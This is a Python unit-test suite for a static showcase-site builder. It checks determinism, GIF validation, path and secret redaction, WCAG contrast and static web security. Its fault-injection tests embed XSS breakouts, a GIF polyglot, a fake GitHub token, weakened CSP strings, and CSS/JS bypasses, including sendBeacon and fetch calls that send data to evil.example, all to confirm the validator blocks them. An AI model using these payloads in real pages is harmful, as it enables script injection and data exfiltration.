# ---
# title: test-cli-showcase
# description: cli-showcase 요구사항 TEST-001~TEST-010 단위·통합·OWASP ASVS 정적 보안·WCAG 대비·결함 주입 반증 테스트
# authors: [coralstay, ai-antigravity]
# license: AGPL-3.0-only
# status: draft
# created_date: '2026-12-17'
# updated_date: '2026-12-17'
# ---
# [왜] specs/SRS.md와 specs/RTM.md에 선언된 ASM-001~NFR-005(TEST-001~TEST-010)를 거짓 통과(False Green) 없는
#   결정론적 자동 테스트로 검증하고, 결함 주입·우회 페이로드 주입 시 검증기가 실제로 exit 1로 실패함을 반증한다.
#   참고 표준: ISO/IEC/IEEE 29119-3, ISTQB CTFL v4.0.1, OWASP ASVS v5.0.0, WCAG 2.1 AA.
# [동작] 준비: 임시 디렉터리·모의 카탈로그·실제 docs/ → 실행: site_data 및 build_site.py 서브프로세스 →
#   단언: 종료 코드(0/1/2/141), 결정론적 바이트 동치, 경로·비밀 살균, HTML5/CSP/CSS/JS 우회 차단, GIF89a 블록 검증, WCAG 대비.
# [확인] python3 -B -m unittest discover -s tests -p "test_*.py" -v, ruff check, arch-fitness.py --strict ., source-header lint --strict.
# [한계] 동적 계획법·JavaScriptCore 런타임 동치·DOM 렌더링·실전 파이프 검증은 tests/test_pipe_dp_and_runtime.py가 담당한다.

"""Zero-False-Green unit, integration, security, WCAG contrast, and fault-injection tests."""

from __future__ import annotations

import io
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
from contextlib import redirect_stdout
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parent.parent
SCRIPTS_DIR = REPO_ROOT / "scripts"
if str(SCRIPTS_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPTS_DIR))

import build_site
import site_data

# Structurally valid 1x1 GIF89a with comment extension sub-blocks padded to >= MIN_GIF_BYTES and exact 0x3B trailer.
_COMMENT_SUB_BLOCKS = b"\x21\xfe" + (b"\xc8" + (b"A" * 200)) * 6 + b"\x00"
MINIMAL_VALID_GIF = (
    b"GIF89a\x01\x00\x01\x00\x00\x00\x00\x2c\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x01\x44\x00"
    + _COMMENT_SUB_BLOCKS
    + b";"
)
FAKE_ZERO_GIF = b"GIF89a" + (b"\x00" * 2048)
STRICT_CSP = (
    "default-src 'self'; connect-src 'self'; img-src 'self'; style-src 'self'; script-src 'self'; "
    "object-src 'none'; frame-src 'none'; media-src 'none'; worker-src 'none'; "
    "manifest-src 'none'; base-uri 'none'; form-action 'none';"
)
VALID_HEAD_HTML = (
    f'<!DOCTYPE html><html><head><meta http-equiv="Content-Security-Policy" content="{STRICT_CSP}"></head>'
    '<body><script src="data.js" defer></script><script src="app.js" defer></script></body></html>'
)


def _relative_luminance(hex_color: str) -> float:
    cleaned = hex_color.lstrip("#")
    channels = [int(cleaned[index:index + 2], 16) / 255.0 for index in (0, 2, 4)]
    linear = [val / 12.92 if val <= 0.04045 else ((val + 0.055) / 1.055) ** 2.4 for val in channels]
    return 0.2126 * linear[0] + 0.7152 * linear[1] + 0.0722 * linear[2]


def _contrast_ratio(foreground_hex: str, background_hex: str) -> float:
    lum_first = _relative_luminance(foreground_hex)
    lum_second = _relative_luminance(background_hex)
    return (max(lum_first, lum_second) + 0.05) / (min(lum_first, lum_second) + 0.05)


def _extract_css_tokens(block_text: str) -> dict[str, str]:
    return {
        match.group(1): match.group(2)
        for match in re.finditer(r"--([a-z-]+):\s*(#[0-9a-fA-F]{6})\s*;", block_text)
    }


def _write_clean_security_fixture(docs_dir: Path, html_body: str = VALID_HEAD_HTML, css_body: str = "body { margin: 0; }", js_body: str = '"use strict";') -> None:
    (docs_dir / "index.html").write_text(html_body, encoding="utf-8")
    (docs_dir / "styles.css").write_text(css_body, encoding="utf-8")
    (docs_dir / "app.js").write_text(js_body, encoding="utf-8")


class TestCliShowcaseContracts(unittest.TestCase):
    """Cover TEST-001 and TEST-003 through TEST-010 mapped in specs/RTM.md."""

    def test_001_invalid_catalog_and_boolean_version_rejected_with_exit_2(self) -> None:
        with tempfile.TemporaryDirectory() as temp_dir:
            bad_catalog = Path(temp_dir) / "broken.json"
            bad_catalog.write_text("{not valid json", encoding="utf-8")
            with self.assertRaises(ValueError):
                site_data.load_catalog_json(bad_catalog)
            bool_version = Path(temp_dir) / "bool.json"
            bool_version.write_text(
                json.dumps({"schema_version": True, "commands": [], "oss_commands": [], "builtin_commands": [], "pipe_recipes": []}),
                encoding="utf-8",
            )
            with self.assertRaises(ValueError):
                site_data.load_catalog_json(bool_version)
            wrong_version = Path(temp_dir) / "v2.json"
            wrong_version.write_text(json.dumps({"schema_version": 2}), encoding="utf-8")
            self.assertEqual(build_site.main(["--catalog", str(wrong_version), "--dry-run"]), 2)

    def test_003_deterministic_dataset_assembly_and_real_disk_write_idempotency(self) -> None:
        catalog = site_data.load_catalog_json(build_site.DEFAULT_CATALOG_PATH)
        samples = {"01-catalog-audit": '{"verdict": "PASS"}', "16-domain-freq-bat-view": "  12 pipe\n   6 shell"}
        dataset = site_data.build_showcase_dataset(catalog, samples)
        first = json.dumps(dataset, ensure_ascii=False, indent=2)
        second = json.dumps(site_data.build_showcase_dataset(catalog, samples), ensure_ascii=False, indent=2)
        self.assertEqual(first, second)
        self.assertEqual(dataset["counts"]["self"], len(catalog["commands"]))
        self.assertEqual(dataset["counts"]["oss"], len(catalog["oss_commands"]))
        self.assertEqual(dataset["counts"]["builtin"], len(catalog["builtin_commands"]))
        self.assertEqual(dataset["counts"]["dp_modeled_commands"] + dataset["counts"]["dp_unmodeled_commands"], dataset["counts"]["total"])
        command_keys = [(item["kind"], item["domain"], item["cmd"]) for item in dataset["commands"]]
        self.assertEqual(command_keys, sorted(command_keys))
        scenario16 = next(item for item in dataset["scenarios"] if item["id"] == "16-domain-freq-bat-view")
        self.assertTrue(scenario16["sample_output"].startswith("  12 pipe"))
        with tempfile.TemporaryDirectory() as temp_dir:
            docs_dir = Path(temp_dir) / "docs"
            self.assertEqual(build_site.main(["--docs-dir", str(docs_dir), "--json"]), 0)
            first_json = (docs_dir / "data.json").read_bytes()
            first_js = (docs_dir / "data.js").read_bytes()
            self.assertEqual((docs_dir / "data.json").stat().st_mode & 0o777, 0o644)
            self.assertEqual((docs_dir / "data.js").stat().st_mode & 0o777, 0o644)
            self.assertEqual(build_site.main(["--docs-dir", str(docs_dir), "--json"]), 0)
            self.assertEqual((docs_dir / "data.json").read_bytes(), first_json)
            self.assertEqual((docs_dir / "data.js").read_bytes(), first_js)

    def test_004_dry_run_emits_canonical_json_without_writing_disk(self) -> None:
        with tempfile.TemporaryDirectory() as temp_dir:
            docs_dir = Path(temp_dir) / "docs"
            buffer = io.StringIO()
            with redirect_stdout(buffer):
                exit_code = build_site.main(["--docs-dir", str(docs_dir), "--dry-run", "--json"])
            self.assertEqual(exit_code, 0)
            self.assertFalse((docs_dir / "data.json").exists())
            self.assertFalse((docs_dir / "data.js").exists())
            payload = json.loads(buffer.getvalue())
            self.assertEqual((payload["schema_version"], payload["tool"], payload["verdict"]), (1, "build-site", "PASS"))
            self.assertTrue(payload["summary"]["dry_run"])
            self.assertEqual(len(payload["items"]), len(site_data.SCENARIO_DEFINITIONS))
            self.assertEqual(build_site.main(["--docs-dir", str(docs_dir), "--dry-run", "--json", "--format", "ndjson"]), 2)
            file_blocker = Path(temp_dir) / "not_a_dir"
            file_blocker.write_text("x", encoding="utf-8")
            self.assertEqual(build_site.main(["--docs-dir", str(file_blocker)]), 1)

    def test_005_live_docs_pass_strict_integrity_check_within_2000ms(self) -> None:
        start_time = time.monotonic()
        buffer = io.StringIO()
        with redirect_stdout(buffer):
            exit_code = build_site.main(["--check", "--strict", "--json"])
        elapsed_ms = (time.monotonic() - start_time) * 1000.0
        self.assertEqual(exit_code, 0, buffer.getvalue())
        self.assertLess(elapsed_ms, 2000.0)
        payload = json.loads(buffer.getvalue())
        self.assertEqual(payload["verdict"], "PASS")
        self.assertTrue(payload["summary"]["strict"])
        self.assertEqual(payload["summary"]["findings"], 0)
        ndjson_buffer = io.StringIO()
        with redirect_stdout(ndjson_buffer):
            ndjson_exit = build_site.main(["--check", "--strict", "--format", "ndjson"])
        self.assertEqual(ndjson_exit, 0)
        ndjson_lines = [line for line in ndjson_buffer.getvalue().splitlines() if line.strip()]
        self.assertEqual(len(ndjson_lines), 1)
        self.assertEqual(json.loads(ndjson_lines[0])["verdict"], "PASS")

    def test_006_fault_injection_blocks_gif_truncation_leaks_and_dataset_drift(self) -> None:
        catalog = site_data.load_catalog_json(build_site.DEFAULT_CATALOG_PATH)
        with tempfile.TemporaryDirectory() as temp_dir:
            repo_copy = Path(temp_dir) / "repo"
            docs_dir = repo_copy / "docs"
            shutil.copytree(REPO_ROOT / "docs", docs_dir)
            shutil.copytree(REPO_ROOT / "specs", repo_copy / "specs")
            shutil.copytree(REPO_ROOT / "tapes", repo_copy / "tapes")
            first_gif = docs_dir / "assets" / "gifs" / "01-catalog-audit.gif"
            real_gif_bytes = first_gif.read_bytes()

            first_gif.unlink()
            self.assertIn("MISSING_GIF", {item["code"] for item in site_data.verify_site_artifacts(docs_dir, catalog)})
            first_gif.write_bytes(real_gif_bytes[:2048] + b";")
            self.assertIn("INVALID_GIF_HEADER", {item["code"] for item in site_data.verify_site_artifacts(docs_dir, catalog)})
            first_gif.write_bytes(b"GIF89a\x01\x00\x01\x00\x00\x00\x00/*poly*/,alert(1);" + (b"A" * 1500) + b";")
            self.assertIn("INVALID_GIF_HEADER", {item["code"] for item in site_data.verify_site_artifacts(docs_dir, catalog)})
            first_gif.write_bytes(FAKE_ZERO_GIF)
            self.assertIn("INVALID_GIF_HEADER", {item["code"] for item in site_data.verify_site_artifacts(docs_dir, catalog)})
            first_gif.write_bytes(MINIMAL_VALID_GIF)
            self.assertEqual(site_data.verify_site_artifacts(docs_dir, catalog, strict=True), [])

            tape_file = repo_copy / "tapes" / "01-catalog-audit.tape"
            original_tape = tape_file.read_text(encoding="utf-8")
            tape_file.write_text(original_tape + "\n# /Users/leaked/secret\n", encoding="utf-8")
            self.assertIn("LOCAL_HOME_PATH_LEAK", {item["code"] for item in site_data.verify_site_artifacts(docs_dir, catalog, strict=True)})
            tape_file.unlink()
            self.assertIn("MISSING_TAPE", {item["code"] for item in site_data.verify_site_artifacts(docs_dir, catalog, strict=True)})
            tape_file.write_text(original_tape, encoding="utf-8")

    def test_006b_fault_injection_blocks_data_tampering_escaped_leaks_and_breakout(self) -> None:
        catalog = site_data.load_catalog_json(build_site.DEFAULT_CATALOG_PATH)
        with tempfile.TemporaryDirectory() as temp_dir:
            repo_copy = Path(temp_dir) / "repo"
            docs_dir = repo_copy / "docs"
            shutil.copytree(REPO_ROOT / "docs", docs_dir)
            shutil.copytree(REPO_ROOT / "specs", repo_copy / "specs")
            data_path = docs_dir / "data.json"
            data_js_path = docs_dir / "data.js"
            original = json.loads(data_path.read_text(encoding="utf-8"))

            tampered = json.loads(json.dumps(original))
            tampered["scenarios"][0]["sample_output"] = "TAMPERED_SAMPLE"
            raw_tampered = json.dumps(tampered, ensure_ascii=False, indent=2) + "\n"
            data_path.write_text(raw_tampered, encoding="utf-8")
            data_js_path.write_text(f"{site_data.DATA_JS_PREFIX}{raw_tampered.rstrip()};\n", encoding="utf-8")
            self.assertIn("SAMPLE_OUTPUT_DRIFT", {item["code"] for item in site_data.verify_site_artifacts(docs_dir, catalog, strict=True)})

            fake_pat = "ghp_" + "1234567890abcdef1234567890abcdef1234"
            escaped_leak = raw_tampered.replace("TAMPERED_SAMPLE", r"\/Users\/alice\/secret " + fake_pat)
            data_path.write_text(escaped_leak, encoding="utf-8")
            data_js_path.write_text(f"{site_data.DATA_JS_PREFIX}{escaped_leak.rstrip()};\n", encoding="utf-8")
            leak_codes = {item["code"] for item in site_data.verify_site_artifacts(docs_dir, catalog, strict=True)}
            self.assertTrue({"LOCAL_HOME_PATH_LEAK", "SECRET_LEAK"}.issubset(leak_codes))

            data_js_path.write_text(f"{site_data.DATA_JS_PREFIX}{raw_tampered.replace('TAMPERED_SAMPLE', '</script><script>alert(1)</script>').rstrip()};\n", encoding="utf-8")
            self.assertIn("UNSAFE_DATA_JS_BREAKOUT", {item["code"] for item in site_data.verify_site_artifacts(docs_dir, catalog, strict=True)})

            drifted_pipeline = json.loads(json.dumps(original))
            drifted_pipeline["dp"]["total_all"] = 0
            data_path.write_text(json.dumps(drifted_pipeline), encoding="utf-8")
            self.assertIn("DATASET_DRIFT", {item["code"] for item in site_data.verify_site_artifacts(docs_dir, catalog, strict=False)})

            (docs_dir / "evil.html").write_text("<script>alert(1)</script>", encoding="utf-8")
            self.assertIn("UNEXPECTED_DOCS_FILE", {item["code"] for item in site_data.verify_site_artifacts(docs_dir, catalog, strict=True)})

    def test_007_sanitize_public_text_redacts_home_paths(self) -> None:
        sample = "path=/Users/alice_dev/githubs/bin and /home/bob/work"
        cleaned = site_data.sanitize_public_text(sample)
        self.assertEqual(cleaned, "path=~/githubs/bin and ~/work")

    def test_008_static_page_contains_deterministic_lead_architecture_svgs_and_wcag_tokens(self) -> None:
        html_text = (REPO_ROOT / "docs" / "index.html").read_text(encoding="utf-8")
        self.assertIn("결정론적(Deterministic)", html_text)
        for marker in (
            'id="architecture"',
            'id="scenarios"',
            'id="dp-explorer"',
            'id="catalog"',
            'id="pipe-matrix"',
            'id="standards"',
            'id="gif-lightbox"',
            'class="skip-link"',
            'id="nav-dp-total"',
            'rel="icon" href="favicon.svg"',
            '<script src="data.js" defer></script>',
            '<script src="app.js" defer></script>',
            'id="svg-arch-1-title"',
            'id="svg-arch-2-title"',
        ):
            self.assertIn(marker, html_text)
        self.assertTrue((REPO_ROOT / "docs" / "favicon.svg").is_file())
        styles_text = (REPO_ROOT / "docs" / "styles.css").read_text(encoding="utf-8")
        root_match = re.search(r":root\s*\{([^}]*)\}", styles_text)
        light_match = re.search(r'\[data-theme="light"\]\s*\{([^}]*)\}', styles_text)
        self.assertIsNotNone(root_match)
        self.assertIsNotNone(light_match)
        for theme_tokens in (_extract_css_tokens(root_match.group(1)), _extract_css_tokens(light_match.group(1))):
            self.assertGreaterEqual(_contrast_ratio(theme_tokens["ink"], theme_tokens["bg"]), 4.5)
            self.assertGreaterEqual(_contrast_ratio(theme_tokens["muted"], theme_tokens["surface"]), 4.5)
            self.assertGreaterEqual(_contrast_ratio(theme_tokens["accent"], theme_tokens["surface"]), 4.5)

    def test_009_closed_pipe_exits_141_without_stderr_traceback(self) -> None:
        read_fd, write_fd = os.pipe()
        os.close(read_fd)
        try:
            completed = subprocess.run(
                [sys.executable, str(SCRIPTS_DIR / "build_site.py"), "--help"],
                stdout=write_fd,
                stderr=subprocess.PIPE,
                timeout=10,
                check=False,
            )
        finally:
            os.close(write_fd)
        self.assertEqual(completed.returncode, 141)
        self.assertEqual(completed.stderr, b"")

    def test_010_owasp_asvs_blocks_duplicate_attrs_csp_smuggling_and_html_sinks(self) -> None:
        self.assertEqual(site_data._check_static_web_security(REPO_ROOT / "docs"), [])
        with tempfile.TemporaryDirectory() as temp_dir:
            bad_docs = Path(temp_dir) / "docs"
            bad_docs.mkdir()
            _write_clean_security_fixture(
                bad_docs,
                html_body=f'<html><head><meta http-equiv="Content-Security-Policy" content="default-src * \'unsafe-inline\'" content="{STRICT_CSP}"></head><body><script src="data.js"></script><script src="app.js"></script></body></html>',
            )
            self.assertIn("DUPLICATE_HTML_ATTRIBUTE", {item["code"] for item in site_data._check_static_web_security(bad_docs)})

            weak_csp_vectors = (
                "default-src 'self' 'unsafe-inline'; script-src 'self'; style-src 'self'; object-src 'none'; base-uri 'none'; form-action 'none';",
                f"{STRICT_CSP} script-src-elem 'self' evil.example;",
                "default-src 'self'; connect-src 'self'; img-src 'self'; style-src 'self'; script-src 'self' 'unsafe-inline',; object-src 'none'; frame-src 'none'; media-src 'none'; worker-src 'none'; manifest-src 'none'; base-uri 'none'; form-action 'none';",
                "default-src 'self'; connect-src 'self'; img-src 'self'; style-src 'self'; script-src 'self'; object-src 'none' 'self'; frame-src 'none'; media-src 'none'; worker-src 'none'; manifest-src 'none'; base-uri 'none'; form-action 'none';",
            )
            for weak_policy in weak_csp_vectors:
                _write_clean_security_fixture(bad_docs, html_body=f'<html><head><meta http-equiv="Content-Security-Policy" content="{weak_policy}"></head><body><script src="data.js"></script><script src="app.js"></script></body></html>')
                self.assertIn("WEAK_CSP", {item["code"] for item in site_data._check_static_web_security(bad_docs)})

            _write_clean_security_fixture(bad_docs, html_body=f'<html><head><template><meta http-equiv="Content-Security-Policy" content="{STRICT_CSP}"></template></head><body><script src="data.js"></script><script src="app.js"></script></body></html>')
            self.assertIn("MISSING_CSP", {item["code"] for item in site_data._check_static_web_security(bad_docs)})

            for html_bypass in (
                '<script src="https:\\\\evil.example/x.js"></script>',
                '<img src="blob:https://evil.example/123">',
                '<base href="/other-repo/">',
                '<form action="/steal"></form>',
                '<div style="color:red"></div>',
            ):
                _write_clean_security_fixture(bad_docs, html_body=VALID_HEAD_HTML.replace("</body>", html_bypass + "</body>"))
                self.assertTrue(site_data._check_static_web_security(bad_docs), f"Failed to block HTML bypass: {html_bypass}")

    def test_010b_owasp_asvs_blocks_css_escapes_js_sinks_and_missing_dom_wiring(self) -> None:
        with tempfile.TemporaryDirectory() as temp_dir:
            bad_docs = Path(temp_dir) / "docs"
            bad_docs.mkdir()
            for css_bypass in (
                'body { background: url(" https://evil.example/a.png"); }',
                'body { background: \\75 rl("https://evil.example/a.png"); }',
                'body { background: url("ht\\\ntps://evil.example/a.png"); }',
                'body { background: image-set("local.png" 1x, "https://evil.example/b.png" 2x); }',
            ):
                _write_clean_security_fixture(bad_docs, css_body=css_bypass)
                self.assertIn("EXTERNAL_CSS_RESOURCE", {item["code"] for item in site_data._check_static_web_security(bad_docs)}, css_bypass)

            for js_bypass in (
                'Reflect.construct(Function, ["return 1"])();',
                '[].constructor.constructor("return 1")();',
                'navigator.sendBeacon("https://evil.example/leak", "x");',
                'window.location.assign("javascript:alert(1)");',
                'const target = "https://evil.example"; fetch(target);',
                'document.body.setAttribute("onclick", "alert(1)");',
            ):
                _write_clean_security_fixture(bad_docs, js_body=js_bypass)
                self.assertIn("UNSAFE_DOM_SINK", {item["code"] for item in site_data._check_static_web_security(bad_docs)}, js_bypass)

            _write_clean_security_fixture(bad_docs, html_body=VALID_HEAD_HTML.replace('<script src="app.js" defer></script>', ""))
            self.assertIn("MISSING_SCRIPT_TAG", {item["code"] for item in site_data._check_static_web_security(bad_docs)})

            _write_clean_security_fixture(bad_docs, js_body='document.getElementById("nonexistent-node");')
            self.assertIn("MISSING_DOM_ID", {item["code"] for item in site_data._check_static_web_security(bad_docs)})


if __name__ == "__main__":
    unittest.main()
